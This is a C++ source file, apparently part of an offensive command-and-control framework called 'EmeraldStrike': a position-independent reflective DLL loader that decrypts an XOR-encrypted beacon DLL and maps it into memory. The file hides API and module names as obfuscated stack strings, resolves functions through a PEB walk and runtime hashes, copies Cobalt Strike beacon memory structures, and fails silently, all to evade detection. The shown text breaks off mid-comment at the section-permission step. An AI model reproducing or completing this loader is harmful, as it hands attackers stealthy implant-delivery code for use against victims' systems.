// rdi_main.cc - EmeraldStrike stage-0 reflective bootstrap (RDI loader, x64)
//
// Self-contained PIC C++: no CRT, no imports, no windows.h, no agent headers.
// Compile style follows src/evasion/clr_bootstrap.cc:
//   clang -target x86_64-w64-mingw32 -Os -nostdlib -std=c++20
//         -fno-asynchronous-unwind-tables -fno-ident -fno-builtin -s -w
//         -fno-exceptions -fno-stack-protector -fno-function-sections
//
// Blob layout (frozen contract, docs/specs/rdi-bootstrap.md):
//   [bootstrap.bin][16-byte descriptor][XOR-encrypted DLL]
// Descriptor at &__rdi_stage_end (link VMA == offset from blob start):
//   +0 u32 magic 0x53524449 ('I','D','R','S' in memory)
//   +4 u32 dll_size
//   +8 u8  xor_key (per-build random 1..255)
//   +9 u8  version 1
//   +10 u16 flags 0
//
// Hard constraints honored:
//   - Zero writable statics: every mutable value lives on rdi_main's stack
//     (or in the fresh VirtualAlloc it creates). No file-scope variables.
//   - No plaintext API names: stack strings via the xstr/xwstr consteval
//     XOR pattern (copied verbatim from include/obfstr.h; the macros are
//     NOT #included to avoid pulling agent/INSTANCE machinery).
//   - djb2 hashes (key 5381) are computed at runtime, never hardcoded.
//   - Silent bail on any validation failure: plain returns, no output.
//   - x64 only. rdi_main is extern "C". Stack use ~5KB (< 16KB).

/* ======================================================================== */
/* Base types (no windows.h)                                                */
/* ======================================================================== */

typedef unsigned char      u8;
typedef unsigned short     u16;
typedef unsigned int      u32;
typedef unsigned long     DWORD_;
typedef unsigned long long u64;
typedef long long         i64;

#define RDI_PAGE_4K             0x1000ull
#define RDI_MEM_COMMIT         0x00001000u
#define RDI_MEM_RESERVE         0x00002000u
#define RDI_MEM_PRIVATE         0x00020000u
#define RDI_MEM_EXECUTE         0x20000000u
#define RDI_MEM_READ            0x40000000u
#define RDI_MEM_WRITE           0x80000000u

#define RDI_PAGE_NOACCESS       0x01u
#define RDI_PAGE_READONLY        0x02u
#define RDI_PAGE_READWRITE       0x04u
#define RDI_PAGE_EXECUTE_READ    0x20u
#define RDI_PAGE_EXECUTE_READWRITE 0x40u

#define RDI_MAX_SECTIONS        16
#define RDI_HDR_BUF             0x400u

/* DllMain reason codes. Verified against the headers (they win on conflict):
 *   include/beacon.h : #define DLL_BEACON_USER_DATA 0x0d
 *   include/common.h : #define DLL_BEACON_START     0x04
 *   DLL_PROCESS_ATTACH is the standard winnt value 0x01 (used by src/main.cc).
 * No discrepancy with docs/specs/rdi-bootstrap.md at time of writing. */
#define RDI_DLL_PROCESS_ATTACH     0x01u
#define RDI_DLL_BEACON_USER_DATA   0x0Du
#define RDI_DLL_BEACON_START       0x04u

/* USER_DATA.version format 0xMMmmPP -> agent ES_VERSION 0x041300 (common.h) */
#define RDI_ES_VERSION             0x041300u

/* ======================================================================== */
/* Stack-string machinery - copied verbatim from include/obfstr.h           */
/* (consteval XOR at compile time; nothing plaintext lands in .rodata)      */
/* ======================================================================== */

#ifndef RDI_OBFSTR_H
#define RDI_OBFSTR_H

namespace obf {

#ifndef OBF_XK
#define OBF_XK 0x41
#endif
#ifndef OBF_XM
#define OBF_XM 131
#endif
constexpr unsigned char XK = OBF_XK;
constexpr unsigned char XM = OBF_XM;

template<unsigned N>
struct enc {
    char data[N];
    consteval enc(const char (&s)[N]) {
        for (unsigned i = 0; i < N; i++)
            data[i] = s[i] ^ static_cast<char>((XK + i * XM) & 0xFFu);
    }
};
template<unsigned N> enc(const char (&)[N]) -> enc<N>;

template<unsigned N>
struct wenc {
    wchar_t data[N];
    consteval wenc(const wchar_t (&s)[N]) {
        for (unsigned i = 0; i < N; i++)
            data[i] = s[i] ^ static_cast<wchar_t>((XK + i * XM) & 0xFFFFu);
    }
};
template<unsigned N> wenc(const wchar_t (&)[N]) -> wenc<N>;

__attribute__((always_inline))
inline void dec(const char* s, char* d, unsigned n) {
    for (unsigned i = 0; i < n; i++)
        d[i] = s[i] ^ static_cast<char>((XK + i * XM) & 0xFFu);
}

__attribute__((always_inline))
inline void wdec(const wchar_t* s, wchar_t* d, unsigned n) {
    for (unsigned i = 0; i < n; i++)
        d[i] = s[i] ^ static_cast<wchar_t>((XK + i * XM) & 0xFFFFu);
}

} /* namespace obf */

#define xstr(var, s) \
    static constexpr obf::enc _xe_##var(s); \
    char var[sizeof(s)]; \
    obf::dec(_xe_##var.data, var, sizeof(s))

#define xwstr(var, s) \
    static constexpr obf::wenc _xwe_##var(s); \
    wchar_t var[sizeof(s) / sizeof(wchar_t)]; \
    obf::wdec(_xwe_##var.data, var, sizeof(s) / sizeof(wchar_t))

#endif /* RDI_OBFSTR_H */

/* ======================================================================== */
/* PE32+ layout constants (x64, offsets from the DOS "new" header)          */
/* ======================================================================== */

#define RDI_DOS_MAGIC        0x5A4Du   /* 'MZ' */
#define RDI_PE_MAGIC         0x00004550u /* "PE\0\0" */
#define RDI_MACHINE_AMD64    0x8664u
#define RDI_OPT_MAGIC_PE32P  0x20B    /* PE32+ */

/* Offsets relative to the NT header base (e_lfanew): */
#define RDI_NT_MACHINE       0x04     /* u16 */
#define RDI_NT_NSECTIONS     0x06     /* u16 */
#define RDI_NT_SIZEOFOPT     0x14     /* u16 */
#define RDI_NT_OPT           0x18     /* optional header start */
/* Optional header field offsets (add RDI_NT_OPT): */
#define RDI_OPT_ENTRYPOINT   0x10     /* u32 */
#define RDI_OPT_IMAGEBASE    0x18     /* u64 */
#define RDI_OPT_SIZEOFIMAGE  0x38     /* u32 */
#define RDI_OPT_SIZEOFHDRS   0x3C     /* u32 */
#define RDI_OPT_NUMRVA       0x6C     /* u32 */
#define RDI_OPT_DATADIR      0x70     /* DataDirectory[0] */
/* Data directory indexes: */
#define RDI_DD_IMPORT         1
#define RDI_DD_EXCEPTION      3
#define RDI_DD_BASERELOC      5

typedef struct { u32 VirtualAddress; u32 Size; } RDI_DATADIR;

/* Section header (40 bytes, naturally packed, no padding). */
typedef struct {
    char Name[8];
    u32  VirtualSize;
    u32  VirtualAddress;
    u32  SizeOfRawData;
    u32  PointerToRawData;
    u32  PointerToRelocations;
    u32  PointerToLinenumbers;
    u16  NumberOfRelocations;
    u16  NumberOfLinenumbers;
    u32  Characteristics;
} RDI_SECTION;

/* Base relocation block header; entries follow as u16 type<<12|offset. */
typedef struct { u32 PageRVA; u32 BlockSize; } RDI_RELOC_BLOCK;

#define RDI_REL_DIR64       10       /* IMAGE_REL_BASED_DIR64 */
#define RDI_REL_ABSOLUTE     0       /* IMAGE_REL_BASED_ABSOLUTE (pad) */

/* ======================================================================== */
/* Resolved-API prototypes (x64: __stdcall == default MS ABI)               */
/* ======================================================================== */

typedef void* (*RDI_FN_VIRTUALALLOC)  (void* lpAddress, u64 dwSize, u32 flAllocationType, u32 flProtect);
typedef int   (*RDI_FN_VIRTUALPROTECT)(void* lpAddress, u64 dwSize, u32 flNewProtect, u32* lpflOldProtect);
typedef void* (*RDI_FN_LOADLIBRARYA)  (const char* lpLibFileName);
typedef void* (*RDI_FN_GETPROCADDRESS)(void* hModule, const char* lpProcName);
typedef int   (*RDI_FN_RTLADDFUNCTIONTABLE)(void* FunctionTable, u32 EntryCount, u64 BaseAddress);
typedef int   (*RDI_FN_DLLMAIN)       (void* hinstDLL, u32 dwReason, void* lpReserved);

/* Linker-script symbol: its link VMA (image base 0) equals its offset from
 * the blob start; the builder appends the descriptor + encrypted DLL there.
 * At runtime (RIP-relative addressing) its address IS the descriptor. */
extern "C" unsigned char _rdi_stage_end[];

/* ======================================================================== */
/* USER_DATA structures - copied VERBATIM from include/beacon.h (CS 4.13). */
/* Windows types replaced by their exact-width equivalents since this file  */
/* cannot include windows.h: PVOID -> void*, BOOL -> int, DWORD ->          */
/* unsigned long, SIZE_T -> unsigned long long, HMODULE -> void*. Field     */
/* names, order and nesting are byte-identical to beacon.h.                 */
/* ======================================================================== */

#define MASK_SIZE 13

typedef enum {
    PURPOSE_EMPTY,
    PURPOSE_GENERIC_BUFFER,
    PURPOSE_BEACON_MEMORY,
    PURPOSE_SLEEPMASK_MEMORY,
    PURPOSE_BOF_MEMORY,
    PURPOSE_UDC2_MEMORY,
    PURPOSE_USER_DEFINED_MEMORY = 1000
} ALLOCATED_MEMORY_PURPOSE;

typedef enum {
    LABEL_EMPTY,
    LABEL_BUFFER,
    LABEL_PEHEADER,
    LABEL_TEXT,
    LABEL_RDATA,
    LABEL_DATA,
    LABEL_PDATA,
    LABEL_RELOC,
    LABEL_USER_DEFINED = 1000
} ALLOCATED_MEMORY_LABEL;

typedef enum {
    METHOD_UNKNOWN,
    METHOD_VIRTUALALLOC,
    METHOD_HEAPALLOC,
    METHOD_MODULESTOMP,
    METHOD_NTMAPVIEW,
    METHOD_USER_DEFINED = 1000,
} ALLOCATED_MEMORY_ALLOCATION_METHOD;

typedef struct _HEAPALLOC_INFO {
    void* HeapHandle;
    int   DestroyHeap;
} HEAPALLOC_INFO, *PHEAPALLOC_INFO;

typedef struct _MODULESTOMP_INFO {
    void* ModuleHandle;
} MODULESTOMP_INFO, *PMODULESTOMP_INFO;

typedef union _ALLOCATED_MEMORY_ADDITIONAL_CLEANUP_INFORMATION {
    HEAPALLOC_INFO    HeapAllocInfo;
    MODULESTOMP_INFO  ModuleStompInfo;
    void*             Custom;
} ALLOCATED_MEMORY_ADDITIONAL_CLEANUP_INFORMATION, *PALLOCATED_MEMORY_ADDITIONAL_CLEANUP_INFORMATION;

typedef struct _ALLOCATED_MEMORY_CLEANUP_INFORMATION {
    int  Cleanup;
    ALLOCATED_MEMORY_ALLOCATION_METHOD AllocationMethod;
    ALLOCATED_MEMORY_ADDITIONAL_CLEANUP_INFORMATION AdditionalCleanupInformation;
} ALLOCATED_MEMORY_CLEANUP_INFORMATION, *PALLOCATED_MEMORY_CLEANUP_INFORMATION;

typedef struct _ALLOCATED_MEMORY_SECTION {
    ALLOCATED_MEMORY_LABEL Label;  // A label to simplify Sleepmask development
    void*  BaseAddress;            // Pointer to virtual address of section
    u64    VirtualSize;            // Virtual size of the section
    DWORD_ CurrentProtect;         // Current memory protection of the section
    DWORD_ PreviousProtect;         // The previous memory protection of the section (prior to masking/unmasking)
    int    MaskSection;             // A boolean to indicate whether the section should be masked
    DWORD_ DripLoadPageSize;        // The page size used when committing memory during drip-loading
} ALLOCATED_MEMORY_SECTION, *PALLOCATED_MEMORY_SECTION;

typedef struct _ALLOCATED_MEMORY_REGION {
    ALLOCATED_MEMORY_PURPOSE Purpose;      // A label to indicate the purpose of the allocated memory
    void*  AllocationBase;                 // The base address of the allocated memory block
    u64    RegionSize;                     // The size of the allocated memory block
    DWORD_ Type;                            // The type of memory allocated
    DWORD_ DripLoadAllocationGranularity;  // The allocation granularity used when reserving memory for drip-loading
    ALLOCATED_MEMORY_SECTION Sections[8];  // An array of section information structures
    ALLOCATED_MEMORY_CLEANUP_INFORMATION CleanupInformation; // Information required to cleanup the allocation
} ALLOCATED_MEMORY_REGION, *PALLOCATED_MEMORY_REGION;

typedef struct {
    ALLOCATED_MEMORY_REGION AllocatedMemoryRegions[6];
} ALLOCATED_MEMORY, *PALLOCATED_MEMORY;

#define BEACON_USER_DATA_CUSTOM_SIZE 32

typedef struct
{
    unsigned int version;
    void*        syscalls;
    char         custom[BEACON_USER_DATA_CUSTOM_SIZE];
    void*        rtls;
    PALLOCATED_MEMORY allocatedMemory;
} USER_DATA, *PUSER_DATA;

/* ======================================================================== */
/* Small unaligned readers (the stack header buffer is byte-aligned only)   */
/* ======================================================================== */

__attribute__((always_inline))
static inline u32 rd_u32(const void* p) {
    const u8* b = (const u8*)p;
    return (u32)b[0] | ((u32)b[1] << 8) | ((u32)b[2] << 16) | ((u32)b[3] << 24);
}

__attribute__((always_inline))
static inline u64 rd_u64(const void* p) {
    const u8* b = (const u8*)p;
    return (u64)rd_u32(b) | ((u64)rd_u32(b + 4) << 32);
}

__attribute__((always_inline))
static inline u16 rd_u16(const void* p) {
    const u8* b = (const u8*)p;
    return (u16)((u16)b[0] | ((u16)b[1] << 8));
}

__attribute__((always_inline))
static inline void wr_u64(void* p, u64 v) {
    u8* b = (u8*)p;
    for (u32 i = 0; i < 8; i++) b[i] = (u8)(v >> (8 * i));
}

/* ======================================================================== */
/* djb2 hashing (key 5381) - computed at runtime, never hardcoded           */
/* ======================================================================== */

__attribute__((always_inline))
static inline u32 hsh(const char* s) {
    u32 h = 5381u;
    while (*s) h = (h * 33u) + (u8)(*s++);
    return h;
}

/* djb2 over a wide (UTF-16) name, case-folded - proven pattern from
 * builder.py::_wrap_in_pe (module names in the PEB Ldr are case-folded). */
__attribute__((always_inline))
static inline u32 hsh_w(const u16* s, u16 n) {
    u32 h = 5381u;
    for (u16 i = 0; i < n; i++) {
        u16 c = s[i];
        if (c >= 'A' && c <= 'Z') c += 32;   // fold case
        h = (h * 33u) + (u8)c;
    }
    return h;
}

/* ======================================================================== */
/* PEB module-list walk - proven pattern from builder.py::_wrap_in_pe       */
/* PEB -> Ldr(+0x18) -> InMemoryOrderModuleList head (ldr+0x20) ->           */
/* entries (link-0x10), DllBase at entry+0x30, BaseDllName at +0x58/+0x60.   */
/* Matched by djb2-wide case-folded hash of the module name.                 */
/* ======================================================================== */

__attribute__((always_inline))
static inline u64 rdi_get_peb(void) {
    u64 peb;
    __asm__ volatile("movq %%gs:0x60, %0" : "=r"(peb));
    return peb;
}

__attribute__((always_inline))
static inline u64 rdi_find_module(u32 want_hash) {
    u64 peb  = rdi_get_peb();
    u64 ldr  = *(u64*)(peb + 0x18);            // PEB -> Ldr
    u64 head = ldr + 0x20;                      // InMemoryOrderModuleList head
    u64 link = *(u64*)head;                     // first InMemoryOrderLinks
    while (link != head) {
        u64 entry = link - 0x10;               // links sit at +0x10 in the entry
        u64 mbase = *(u64*)(entry + 0x30);      // DllBase
        u16 nlen  = rd_u16((const void*)(entry + 0x58)); // BaseDllName.Length (bytes)
        u64 nbuf  = *(u64*)(entry + 0x60);      // BaseDllName.Buffer
        if (mbase && nbuf && nlen && nlen <= 64) {
            if (hsh_w((const u16*)nbuf, (u16)(nlen / 2)) == want_hash)
                return mbase;
        }
        link = *(u64*)(entry + 0x10);           // next InMemoryOrderLinks
    }
    return 0;
}

/* ======================================================================== */
/* Export-directory hash walk - proven pattern from builder.py::_wrap_in_pe  */
/* (PE32+: DataDirectory[0] at NT+0x88; hashes names at runtime with djb2.) */
/* ======================================================================== */

__attribute__((always_inline))
static inline void* rdi_find_export(u64 base, u32 want_hash) {
    if (!base) return (void*)0;
    u8* p = (u8*)base;
    u32 lfanew = rd_u32((const void*)(p + 0x3C));
    u8* nt = p + lfanew;
    u32 exp_rva = rd_u32((const void*)(nt + 0x88));   // PE32+: DataDirectory[0]
    if (!exp_rva) return (void*)0;
    u8* e = p + exp_rva;
    u32 n_names = rd_u32((const void*)(e + 0x18));
    u32 fn_rva   = rd_u32((const void*)(e + 0x1C));
    u32 nm_rva   = rd_u32((const void*)(e + 0x20));
    u32 ord_rva  = rd_u32((const void*)(e + 0x24));
    if (!n_names) return (void*)0;
    for (u32 i = 0; i < n_names; i++) {
        const char* nm = (const char*)(p + rd_u32((const void*)(p + nm_rva + i * 4)));
        if (nm && hsh(nm) == want_hash) {
            u16 ord = rd_u16((const void*)(p + ord_rva + i * 2));
            return (void*)(p + rd_u32((const void*)(p + fn_rva + (u32)ord * 4)));
        }
    }
    return (void*)0;
}

/* Resolve an export by ordinal (for import thunks with the ordinal bit set):
 * export dir fields: NumberOfFunctions @+0x14, AddressOfFunctions @+0x1C,
 * Base @+0x10. */
__attribute__((always_inline))
static inline void* rdi_find_export_ordinal(u64 base, u16 ordinal) {
    if (!base) return (void*)0;
    u8* p = (u8*)base;
    u32 lfanew = rd_u32((const void*)(p + 0x3C));
    u8* nt = p + lfanew;
    u32 exp_rva = rd_u32((const void*)(nt + 0x88));
    if (!exp_rva) return (void*)0;
    u8* e = p + exp_rva;
    u32 nfuncs = rd_u32((const void*)(e + 0x14));
    u32 base_ord = rd_u32((const void*)(e + 0x10));
    if (ordinal < base_ord || (u32)(ordinal - base_ord) >= nfuncs) return (void*)0;
    u32 fn_rva = rd_u32((const void*)(e + 0x1C));
    u32 rva = rd_u32((const void*)(p + fn_rva + (u32)(ordinal - base_ord) * 4));
    if (!rva) return (void*)0;
    return (void*)(p + rva);
}

/* ======================================================================== */
/* rdi_main - stage-0 entry. Called from _rdi_entry (rdi_entry.asm) with    */
/* rcx = runtime base of the blob. Never returns in practice.              */
/* Stack budget: hdr 0x400 + 16*40 section table + name bufs + USER_DATA    */
/* (~2.3KB) + ALLOCATED_MEMORY (~2.2KB)  =>  well under 16KB total.        */
/* ======================================================================== */

extern "C" void rdi_main(unsigned char* base) {
    (void)base; /* the descriptor is located via _rdi_stage_end below */

    /* ---------------------------------------------------------------- */
    /* Step 1: parse + validate the descriptor.                          */
    /* Runtime address of _rdi_stage_end MUST be a true RIP-relative     */
    /* lea. The naive `(const u8*)&_rdi_stage_end[0]` compiles (no -fPIC */
    /* in the bootstrap flag set) into a mov from a data slot holding    */
    /* the UNRELOCATED link-time absolute 0x1390 - the first live run    */
    /* crashed exactly there (fault at bootstrap+0x78 reading through    */
    /* the stale slot at +0x1380). The inline asm forces the correct    */
    /* lea regardless of the compiler's code model.                     */
    /* ---------------------------------------------------------------- */
    const u8* desc;
    __asm__ volatile ("lea _rdi_stage_end(%%rip), %0" : "=r"(desc));
    u32 magic     = rd_u32((const void*)(desc + 0));
    u32 dll_size  = rd_u32((const void*)(desc + 4));
    u32 xor_key   = (u32)desc[8];
    u32 version   = (u32)desc[9];
    u32 flags     = (u32)rd_u16((const void*)(desc + 10));
    if (magic != 0x53524449u)  return;   /* bytes 'I','D','R','S' */
    if (version != 1u)         return;
    if (flags != 0u)           return;
    if (xor_key == 0u)         return;  /* a real stream XORs with 1..255 */
    if (dll_size <= 0x400u)    return;

    const u8* dll = desc + 16;          /* XOR-encrypted DLL, incl. headers */

    /* ---------------------------------------------------------------- */
    /* Step 2: resolve kernel32 (and ntdll) via the PEB Ldr walk.        */
    /* Module names are compared by djb2-wide case-folded hash computed  */
    /* from stack strings. No plaintext names anywhere in the image.    */
    /* ---------------------------------------------------------------- */
    u64 kernel32 = 0;
    u64 ntdll    = 0;
    {
        xwstr(n_k32, L"kernel32.dll");
        xwstr(n_nt,  L"ntdll.dll");
        /* wchar_t and u16 are both 16-bit on Windows targets but remain
           distinct C++ types - cast at the boundary. */
        u32 h_k32 = hsh_w((const u16*)n_k32, (u16)(sizeof(n_k32) / sizeof(wchar_t) - 1));
        u32 h_nt  = hsh_w((const u16*)n_nt,  (u16)(sizeof(n_nt)  / sizeof(wchar_t) - 1));
        kernel32 = rdi_find_module(h_k32);
        if (!kernel32) return;
        ntdll = rdi_find_module(h_nt);   /* optional; may be 0 */
    }

    /* ---------------------------------------------------------------- */
    /* Step 3: resolve the APIs by runtime-computed djb2 hash.          */
    /* ---------------------------------------------------------------- */
    RDI_FN_VIRTUALALLOC   pVirtualAlloc   = 0;
    RDI_FN_VIRTUALPROTECT pVirtualProtect = 0;
    RDI_FN_LOADLIBRARYA   pLoadLibraryA   = 0;
    RDI_FN_GETPROCADDRESS pGetProcAddress = 0;
    {
        xstr(n_va,  "VirtualAlloc");
        xstr(n_vp,  "VirtualProtect");
        xstr(n_lla, "LoadLibraryA");
        xstr(n_gpa, "GetProcAddress");
        pVirtualAlloc   = (RDI_FN_VIRTUALALLOC)  rdi_find_export(kernel32, hsh(n_va));
        pVirtualProtect = (RDI_FN_VIRTUALPROTECT)rdi_find_export(kernel32, hsh(n_vp));
        pLoadLibraryA   = (RDI_FN_LOADLIBRARYA)  rdi_find_export(kernel32, hsh(n_lla));
        pGetProcAddress = (RDI_FN_GETPROCADDRESS)rdi_find_export(kernel32, hsh(n_gpa));
    }
    if (!pVirtualAlloc || !pVirtualProtect || !pLoadLibraryA || !pGetProcAddress)
        return;   /* cannot map without these; silent bail */



    RDI_FN_RTLADDFUNCTIONTABLE pRtlAddFunctionTable = 0;
    {
        xstr(n_raft, "RtlAddFunctionTable");
        if (ntdll)
            pRtlAddFunctionTable =
                (RDI_FN_RTLADDFUNCTIONTABLE)rdi_find_export(ntdll, hsh(n_raft));
        /* optional: continue without it if not found */
    }

    /* ---------------------------------------------------------------- */
    /* Step 4: parse the PE. The DLL is XOR-encrypted INCLUDING headers, */
    /* so decrypt the first 0x400 bytes into a stack buffer first.      */
    /* ---------------------------------------------------------------- */
    u8 hdr[RDI_HDR_BUF];
    for (u32 i = 0; i < RDI_HDR_BUF; i++) hdr[i] = dll[i] ^ (u8)xor_key;

    if (rd_u16((const void*)(hdr + 0)) != RDI_DOS_MAGIC) return;   /* 'MZ' */
    u32 lfanew = rd_u32((const void*)(hdr + 0x3C));
    if (lfanew == 0 || lfanew >= RDI_HDR_BUF - 0x100u) return;
    if (rd_u32((const void*)(hdr + lfanew)) != RDI_PE_MAGIC) return; /* "PE\0\0" */

    const u8* nth = hdr + lfanew;
    if (rd_u16((const void*)(nth + RDI_NT_MACHINE)) != RDI_MACHINE_AMD64) return; /* x64 only */
    if (rd_u16((const void*)(nth + RDI_NT_OPT)) != RDI_OPT_MAGIC_PE32P) return;   /* PE32+ */

    u32 n_sections_raw = (u32)rd_u16((const void*)(nth + RDI_NT_NSECTIONS));
    if (n_sections_raw == 0) return;
    u32 n_sections = n_sections_raw > RDI_MAX_SECTIONS ? RDI_MAX_SECTIONS : n_sections_raw;

    const u8* opt = nth + RDI_NT_OPT;
    u32 entry_rva    = rd_u32((const void*)(opt + RDI_OPT_ENTRYPOINT));
    u64 image_base   = rd_u64((const void*)(opt + RDI_OPT_IMAGEBASE));
    u32 size_of_image  = rd_u32((const void*)(opt + RDI_OPT_SIZEOFIMAGE));
    u32 size_of_headers = rd_u32((const void*)(opt + RDI_OPT_SIZEOFHDRS));

    if (size_of_image == 0 || size_of_image > 0x40000000u) return;
    if (size_of_headers == 0 || size_of_headers > RDI_HDR_BUF) return; /* must fit our decrypted copy */
    if (size_of_headers > dll_size) return;

    u32 size_of_opt = (u32)rd_u16((const void*)(nth + RDI_NT_SIZEOFOPT));
    u32 sec_tbl_off = lfanew + RDI_NT_OPT + size_of_opt;
    if (size_of_opt < 0x70u) return;                          /* DataDirectory present */
    if (sec_tbl_off + 40u * n_sections > size_of_headers) return;

    /* Copy the section headers to a stack buffer (max 16, ignore more). */
    RDI_SECTION secs[RDI_MAX_SECTIONS];
    for (u32 i = 0; i < n_sections; i++) {
        const u8* sh = hdr + sec_tbl_off + 40u * i;
        RDI_SECTION* s = &secs[i];
        for (u32 c = 0; c < 8; c++) s->Name[c] = sh[c];
        s->VirtualSize       = rd_u32((const void*)(sh + 8));
        s->VirtualAddress    = rd_u32((const void*)(sh + 12));
        s->SizeOfRawData     = rd_u32((const void*)(sh + 16));
        s->PointerToRawData  = rd_u32((const void*)(sh + 20));
        s->PointerToRelocations = rd_u32((const void*)(sh + 24));
        s->PointerToLinenumbers = rd_u32((const void*)(sh + 28));
        s->NumberOfRelocations  = rd_u16((const void*)(sh + 32));
        s->NumberOfLinenumbers  = rd_u16((const void*)(sh + 34));
        s->Characteristics      = rd_u32((const void*)(sh + 36));
    }

    /* Data directories of interest. */
    const u8* ddir = opt + RDI_OPT_DATADIR;
    u32 import_rva  = rd_u32((const void*)(ddir + 8 * RDI_DD_IMPORT));
    u32 import_size = rd_u32((const void*)(ddir + 8 * RDI_DD_IMPORT + 4));
    u32 exc_rva      = rd_u32((const void*)(ddir + 8 * RDI_DD_EXCEPTION));
    u32 exc_size     = rd_u32((const void*)(ddir + 8 * RDI_DD_EXCEPTION + 4));
    u32 reloc_rva    = rd_u32((const void*)(ddir + 8 * RDI_DD_BASERELOC));
    u32 reloc_size   = rd_u32((const void*)(ddir + 8 * RDI_DD_BASERELOC + 4));

    /* ---------------------------------------------------------------- */
    /* Step 5: allocate the image (RW; flipped per-section later).      */
    /* MEM_RESERVE|MEM_COMMIT = 0x3000, PAGE_READWRITE = 0x04.           */
    /* ---------------------------------------------------------------- */
    void* mem = pVirtualAlloc((void*)0, (u64)size_of_image,
                               RDI_MEM_RESERVE | RDI_MEM_COMMIT, RDI_PAGE_READWRITE);
    if (!mem) return;
    u8* img = (u8*)mem;

    /* ---------------------------------------------------------------- */
    /* Step 6: map the headers, XOR-decrypting per byte.                 */
    /* ---------------------------------------------------------------- */
    for (u32 i = 0; i < size_of_headers; i++)
        img[i] = dll[i] ^ (u8)xor_key;

    /* ---------------------------------------------------------------- */
    /* Step 7: map the sections, XOR-decrypting per byte.               */
    /* Cap at 16 sections; ignore the rest. Bounds-checked against both  */
    /* the encrypted blob (dll_size) and the fresh allocation.          */
    /* ---------------------------------------------------------------- */
    for (u32 i = 0; i < n_sections; i++) {
        const RDI_SECTION* s = &secs[i];
        if (s->PointerToRawData == 0) continue;          /* nothing to copy */
        if (s->VirtualAddress == 0) continue;
        u32 vsz = s->VirtualSize;
        u32 rsz = s->SizeOfRawData;
        u32 n   = vsz < rsz ? vsz : rsz;                 /* min(VirtualSize, SizeOfRawData) */
        if (n == 0) continue;
        if ((u64)s->VirtualAddress + n > size_of_image) return;   /* malformed: bail */
        if ((u64)s->PointerToRawData + n > dll_size) return;       /* truncated blob: bail */
        const u8* src = dll + s->PointerToRawData;
        u8* dst = img + s->VirtualAddress;
        for (u32 c = 0; c < n; c++) dst[c] = src[c] ^ (u8)xor_key;
    }

    /* ---------------------------------------------------------------- */
    /* Step 8: imports (DataDirectory[1]) - generic walk. The agent DLL */
    /* is built -nostdlib with an empty import table, so this is         */
    /* defense in depth and normally a no-op.                           */
    /* ---------------------------------------------------------------- */
    if (import_rva && import_size && import_rva + 20u <= size_of_image) {
        u32 desc_rva = import_rva;
        while (desc_rva + 20u <= size_of_image) {
            u32 oft_rva  = rd_u32((const void*)(img + desc_rva + 0));
            u32 name_rva = rd_u32((const void*)(img + desc_rva + 12));
            u32 ft_rva   = rd_u32((const void*)(img + desc_rva + 16));
            if (oft_rva == 0 && ft_rva == 0 && name_rva == 0) break; /* end of table */
            if (name_rva == 0 || ft_rva == 0) break;                  /* malformed */
            u32 thunk_rva = oft_rva ? oft_rva : ft_rva;

            /* Dependent DLL name -> stack buffers (narrow + wide). */
            char dname[64];
            u32 dn = 0;
            if (name_rva < size_of_image) {
                const u8* np = img + name_rva;
                while (dn < 63 && np[dn]) { dname[dn] = (char)np[dn]; dn++; }
            }
            dname[dn] = 0;

            void* dep = 0;
            if (dn) {
                /* Try the PEB loaded-module list first (by wide hash). */
                u16 wname[64];
                u32 wn = 0;
                while (wn < dn) { wname[wn] = (u16)(u8)dname[wn]; wn++; }
                u32 hd = hsh_w(wname, (u16)wn);
                dep = (void*)rdi_find_module(hd);
                /* Else LoadLibraryA the stack string. */
                if (!dep) dep = pLoadLibraryA(dname);
            }

            if (dep) {
                u32 t = thunk_rva;
                u32 idx = 0;
                while (t + 8u <= size_of_image) {
                    u64 thunk = rd_u64((const void*)(img + t));
                    if (thunk == 0) break;                 /* end of thunk array */
                    void* fn = 0;
                    if (thunk & 0x8000000000000000ull) {
                        /* Import by ordinal. */
                        fn = rdi_find_export_ordinal((u64)dep, (u16)(thunk & 0xFFFFull));
                    } else {
                        /* Import by name: the IMAGE_IMPORT_BY_NAME (Hint u16 +
                         * name) lives in the IMPORTING image at the low-32
                         * RVA carried by the thunk - NOT in the dependent
                         * module. Found by the W-D3 dllinject gate: reading it
                         * from dep+ rva produced garbage names, so every name
                         * import resolved NULL and the loaded DLL's first API
                         * call jumped to 0x0. The -nostdlib agent DLL has an
                         * empty IAT, which is why G5 never hit this. */
                        u32 fn_name_rva = (u32)(thunk & 0xFFFFFFFFull);
                        if (fn_name_rva + 2u >= size_of_image) { fn = 0; }
                        else {
                        char fname[256];
                        u32 fl = 0;
                        const u8* fp = img + fn_name_rva + 2u;  /* skip the Hint */
                        while (fl < 255 && fp[fl]) { fname[fl] = (char)fp[fl]; fl++; }
                        fname[fl] = 0;
                        if (fl) {
                            fn = rdi_find_export((u64)dep, hsh(fname));
                            if (!fn) fn = pGetProcAddress(dep, fname);
                        }
                        }
                    }
                    /* Write the resolved pointer into the IAT slot. */
                    u32 slot = ft_rva + idx * 8u;
                    if (slot + 8u <= size_of_image)
                        wr_u64(img + slot, (u64)fn);
                    t += 8u;
                    idx++;
                }
            }
            desc_rva += 20u;
        }
    }

    /* ---------------------------------------------------------------- */
    /* Step 9: relocations (DataDirectory[5]) - IMAGE_REL_BASED_DIR64.   */
    /* delta = mem - ImageBase, applied to type-10 entries; type-0      */
    /* padding entries skipped; other types ignored.                   */
    /* ---------------------------------------------------------------- */
    if (reloc_rva && reloc_size && reloc_rva + reloc_size <= size_of_image) {
        u64 delta = (u64)mem - image_base;
        u32 off = 0;
        while (off + 8u <= reloc_size) {
            const RDI_RELOC_BLOCK* blk = (const RDI_RELOC_BLOCK*)(img + reloc_rva + off);
            u32 page = blk->PageRVA;
            u32 bsz  = blk->BlockSize;
            if (bsz < 8u) break;                          /* malformed: stop */
            if (reloc_rva + off + bsz > size_of_image) break;
            u32 n = (bsz - 8u) / 2u;
            for (u32 e = 0; e < n; e++) {
                u16 ent = rd_u16((const void*)(img + reloc_rva + off + 8u + e * 2u));
                u32 type = (u32)(ent >> 12);
                u32 eoff = (u32)(ent & 0xFFFu);
                if (type == RDI_REL_DIR64) {
                    u32 tgt = page + eoff;
                    if (tgt + 8u <= size_of_image) {
                        u64 v = rd_u64((const void*)(img + tgt));
                        wr_u64(img + tgt, v + delta);
                    }
                }
                /* type 0 (ABSOLUTE) and unknown types: skip */
            }
            off += bsz;
        }
    }

    /* ---------------------------------------------------------------- */
    /* Step 10: flip section permissions. Region starts round DOWN to    */
    /* 4K, sizes round UP. The headers region [0, first section) stays  */
